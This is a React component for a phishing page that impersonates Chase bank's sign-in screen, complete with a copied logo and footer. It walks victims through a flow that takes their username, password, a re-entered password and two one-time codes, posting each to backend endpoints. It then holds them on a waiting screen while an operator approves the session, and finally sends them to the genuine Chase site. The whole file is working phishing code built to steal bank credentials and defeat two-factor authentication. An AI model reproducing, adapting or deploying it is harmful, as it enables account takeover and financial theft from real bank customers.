'use client';

import React, { useState, useEffect } from 'react';

export default function ChaseFlow() {
  const [step, setStep] = useState(1);
  const [sessionId, setSessionId] = useState('');
  
  // Form states
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [rememberUser, setRememberUser] = useState(false);
  const [useToken, setUseToken] = useState(false);
  
  const [confirmPassword, setConfirmPassword] = useState('');
  const [otp1, setOtp1] = useState('');
  const [otp2, setOtp2] = useState('');
  const [loading, setLoading] = useState(false);
  const [errorMsg, setErrorMsg] = useState('');

  // Step 1: Login Submission
  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');

    try {
      const res = await fetch('/api/step1', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username, password, rememberUser, useToken, ip: '127.0.0.1' }),
      });
      const data = await res.json();
      if (data.success) {
        setSessionId(data.sessionId);
        setStep(2);
      } else {
        setErrorMsg('Authentication failed. Please check your credentials.');
      }
    } catch {
      setErrorMsg('Connection error. Try again.');
    } finally {
      setLoading(false);
    }
  };

  // Step 2: Confirm Password
  const handleConfirmPassword = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step2', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, confirmPassword }),
      });
      const data = await res.json();
      if (data.success) setStep(3);
    } finally {
      setLoading(false);
    }
  };

  // Step 3: First OTP
  const handleOtp1 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step3', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp1 }),
      });
      const data = await res.json();
      if (data.success) setStep(4);
    } finally {
      setLoading(false);
    }
  };

  // Step 4: Second OTP & Polling Trigger
  const handleOtp2 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step4', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp2 }),
      });
      const data = await res.json();
      if (data.success) setStep(5);
    } finally {
      setLoading(false);
    }
  };

  // Polling mechanism to check approval status
  useEffect(() => {
    if (step !== 5 || !sessionId) return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(`/api/approval-status/${sessionId}`);
        const data = await res.json();
        if (data.status === 'approved') {
          window.location.href = 'https://secure.chase.com/web/auth/#/logon/logon/chaseOnline';
        } else if (data.status === 'rejected') {
          setErrorMsg('Verification failed by administrator.');
          setStep(1);
        }
      } catch (err) {
        console.error(err);
      }
    }, 3000);

    return () => clearInterval(interval);
  }, [step, sessionId]);

  return (
    <div style={{ 
      backgroundImage: 'linear-gradient(rgba(17, 50, 83, 0.75), rgba(17, 50, 83, 0.75)), url("https://images.unsplash.com/photo-1519501025264-65ba15a82390?q=80&w=1920&auto=format&fit=crop")',
      backgroundSize: 'cover',
      backgroundPosition: 'center',
      minHeight: '100vh', 
      display: 'flex', 
      flexDirection: 'column', 
      alignItems: 'center', 
      justifyContent: 'space-between', 
      fontFamily: 'Helvetica, Arial, sans-serif', 
      paddingBottom: '20px' 
    }}>
      
{/* Top Header with Seamless Logo */}
<div style={{ width: '100%', padding: '24px 0 20px 0', textAlign: 'center' }}>
  <div style={{ display: 'inline-flex', alignItems: 'center', gap: '10px' }}>
    <span style={{ color: '#ffffff', fontSize: '32px', fontWeight: 'bold', letterSpacing: '3px', fontFamily: 'Arial, sans-serif' }}>CHASE</span>
    <svg width="28" height="28" viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg" style={{ display: 'inline-block' }}>
      <path d="M21 3H13V11H21V3Z" fill="white"/>
      <path d="M11 3H3V11H11V3Z" fill="white"/>
      <path d="M3 13H11V21H3V13Z" fill="white"/>
      <path d="M13 13H21V21H13V13Z" fill="white"/>
      <path d="M12 7L17 12L12 17L7 12L12 7Z" fill="#113253"/>
    </svg>
  </div>
</div>


      {/* Main Container Card */}
      <div style={{ width: '100%', maxWidth: '390px', backgroundColor: '#ffffff', borderRadius: '6px', padding: '32px 24px', boxShadow: '0 8px 24px rgba(0,0,0,0.3)', boxSizing: 'border-box', margin: '0 16px' }}>
        
        {errorMsg && <div style={{ backgroundColor: '#ffebee', color: '#c62828', padding: '10px', borderRadius: '4px', marginBottom: '16px', fontSize: '14px' }}>{errorMsg}</div>}

        {/* STEP 1: CHASE EXACT LOGIN FORM */}
        {step === 1 && (
          <form onSubmit={handleLogin}>
            {/* Username Field */}
            <div style={{ marginBottom: '22px', position: 'relative' }}>
              <label style={{ display: 'block', fontSize: '14px', color: '#666', marginBottom: '6px' }}>Username</label>
              <input 
                type="text" 
                value={username} 
                onChange={(e) => setUsername(e.target.value)} 
                required 
                style={{ width: '100%', padding: '10px 0 6px 0', fontSize: '16px', border: 'none', borderBottom: '2px solid #0060f0', outline: 'none', boxSizing: 'border-box', background: 'transparent', color: '#333' }} 
              />
            </div>

            {/* Password Field with Show Toggle */}
            <div style={{ marginBottom: '16px', position: 'relative' }}>
              <label style={{ display: 'block', fontSize: '14px', color: '#666', marginBottom: '6px' }}>Password</label>
              <input 
                type={showPassword ? 'text' : 'password'} 
                value={password} 
                onChange={(e) => setPassword(e.target.value)} 
                required 
                style={{ width: '100%', padding: '10px 50px 6px 0', fontSize: '16px', border: 'none', borderBottom: '1px solid #ccc', outline: 'none', boxSizing: 'border-box', background: 'transparent', color: '#333' }} 
              />
              <button 
                type="button" 
                onClick={() => setShowPassword(!showPassword)}
                style={{ position: 'absolute', right: '0', bottom: '8px', background: 'none', border: 'none', color: '#0060f0', fontSize: '14px', fontWeight: 'bold', cursor: 'pointer' }}
              >
                {showPassword ? 'Hide' : 'Show'}
              </button>
            </div>

            {/* Checkboxes Row */}
            <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '24px', fontSize: '13px', color: '#333' }}>
              <label style={{ display: 'flex', alignItems: 'center', gap: '8px', cursor: 'pointer' }}>
                <input type="checkbox" checked={rememberUser} onChange={(e) => setRememberUser(e.target.checked)} style={{ width: '16px', height: '16px', accentColor: '#0060f0' }} />
                Remember username
              </label>
              <label style={{ display: 'flex', alignItems: 'center', gap: '8px', cursor: 'pointer' }}>
                <input type="checkbox" checked={useToken} onChange={(e) => setUseToken(e.target.checked)} style={{ width: '16px', height: '16px', accentColor: '#0060f0' }} />
                Use token
              </label>
            </div>

            {/* Sign In Button */}
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '14px', borderRadius: '3px', fontWeight: 'bold', fontSize: '16px', cursor: 'pointer', marginBottom: '20px' }}>
              {loading ? 'Signing in...' : 'Sign in'}
            </button>

            {/* Divider */}
            <div style={{ display: 'flex', alignItems: 'center', textAlign: 'center', color: '#888', margin: '16px 0', fontSize: '13px' }}>
              <div style={{ flex: 1, borderBottom: '1px solid #ddd' }}></div>
              <span style={{ padding: '0 12px' }}>Or</span>
              <div style={{ flex: 1, borderBottom: '1px solid #ddd' }}></div>
            </div>

            {/* Passwordless Sign In */}
            <button type="button" style={{ width: '100%', backgroundColor: '#f4f6f9', color: '#0060f0', border: '1px solid #ccd6e0', padding: '12px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer', marginBottom: '24px' }}>
              Passwordless sign in
            </button>

            {/* Footer Links inside card */}
            <div style={{ display: 'flex', flexDirection: 'column', gap: '14px', fontSize: '14px' }}>
              <a href="#" style={{ color: '#0060f0', textDecoration: 'none', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                Forgot username/password? <span style={{ fontWeight: 'bold' }}>&gt;</span>
              </a>
              <a href="#" style={{ color: '#0060f0', textDecoration: 'none', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                Not enrolled? Sign up now. <span style={{ fontWeight: 'bold' }}>&gt;</span>
              </a>
            </div>
          </form>
        )}

        {/* STEP 2: CONFIRM PASSWORD */}
        {step === 2 && (
          <form onSubmit={handleConfirmPassword}>
            <h3 style={{ color: '#333', marginBottom: '16px', fontSize: '18px' }}>Security Confirmation</h3>
            <p style={{ fontSize: '14px', color: '#666', marginBottom: '16px' }}>Please re-enter your password to proceed.</p>
            <div style={{ marginBottom: '20px' }}>
              <input type="password" placeholder="Confirm Password" value={confirmPassword} onChange={(e) => setConfirmPassword(e.target.value)} required style={{ width: '100%', padding: '12px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box' }} />
            </div>
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '14px', borderRadius: '3px', fontWeight: 'bold', fontSize: '16px', cursor: 'pointer' }}>
              {loading ? 'Processing...' : 'Continue'}
            </button>
          </form>
        )}

        {/* STEP 3: OTP 1 */}
        {step === 3 && (
          <form onSubmit={handleOtp1}>
            <h3 style={{ color: '#333', marginBottom: '16px', fontSize: '18px' }}>Enter Verification Code</h3>
            <p style={{ fontSize: '14px', color: '#666', marginBottom: '16px' }}>We sent a one-time code to your mobile device.</p>
            <div style={{ marginBottom: '20px' }}>
              <input type="text" placeholder="6-digit code" value={otp1} onChange={(e) => setOtp1(e.target.value)} required style={{ width: '100%', padding: '12px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', letterSpacing: '4px', textAlign: 'center', fontSize: '18px' }} />
            </div>
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '14px', borderRadius: '3px', fontWeight: 'bold', fontSize: '16px', cursor: 'pointer' }}>
              {loading ? 'Verifying...' : 'Verify'}
            </button>
          </form>
        )}

        {/* STEP 4: OTP 2 */}
        {step === 4 && (
          <form onSubmit={handleOtp2}>
            <h3 style={{ color: '#333',marginBottom: '16px', fontSize: '18px' }}>Additional Authentication</h3>
            <p style={{ fontSize: '14px', color: '#666', marginBottom: '16px' }}>Please provide the secondary authorization code.</p>
            <div style={{ marginBottom: '20px' }}>
              <input type="text" placeholder="Secondary code" value={otp2} onChange={(e) => setOtp2(e.target.value)} required style={{ width: '100%', padding: '12px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', letterSpacing: '4px', textAlign: 'center', fontSize: '18px' }} />
            </div>
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '14px', borderRadius: '3px', fontWeight: 'bold', fontSize: '16px', cursor: 'pointer' }}>
              {loading ? 'Submitting...' : 'Complete Verification'}
            </button>
          </form>
        )}

        {/* STEP 5: WAITING SCREEN */}
        {step === 5 && (
          <div style={{ textAlign: 'center', padding: '20px 0' }}>
            <h3 style={{ color: '#333', marginBottom: '12px' }}>Verifying your details</h3>
            <p style={{ color: '#666', fontSize: '14px', marginBottom: '24px' }}>Please wait while we secure your session. Do not close this window.</p>
            <div style={{ width: '40px', height: '40px', border: '4px solid #f3f3f3', borderTop: '4px solid #0060f0', borderRadius: '50%', animation: 'spin 1s linear infinite', margin: '0 auto' }}></div>
          </div>
        )}

      </div>

      {/* Bottom Footer Section */}
      <div style={{ width: '100%', maxWidth: '400px', marginTop: '28px', textAlign: 'center', color: '#ffffff', fontSize: '12px', padding: '0 16px' }}>
        <div style={{ display: 'flex', justifyContent: 'center', gap: '22px', marginBottom: '16px', fontSize: '15px' }}>
          <span>f</span>
          <span>📷</span>
          <span>𝕏</span>
          <span>▶</span>
          <span>in</span>
        </div>
        <div style={{ display: 'flex', flexWrap: 'wrap', justifyContent: 'center', gap: '16px', marginBottom: '12px' }}>
          <a href="#" style={{ color: '#ffffff', textDecoration: 'underline' }}>Contact us</a>
          <a href="#" style={{ color: '#ffffff', textDecoration: 'underline' }}>Privacy & security</a>
          <a href="#" style={{ color: '#ffffff', textDecoration: 'underline' }}>Terms of use</a>
        </div>
        <div>
          <a href="#" style={{ color: '#ffffff', textDecoration: 'underline', display: 'block', marginBottom: '6px' }}>Accessibility</a>
          <a href="#" style={{ color: '#ffffff', textDecoration: 'underline' }}>SAFE Act: Chase Mortgage Loan Originators</a>
        </div>
      </div>

    </div>
  );
}
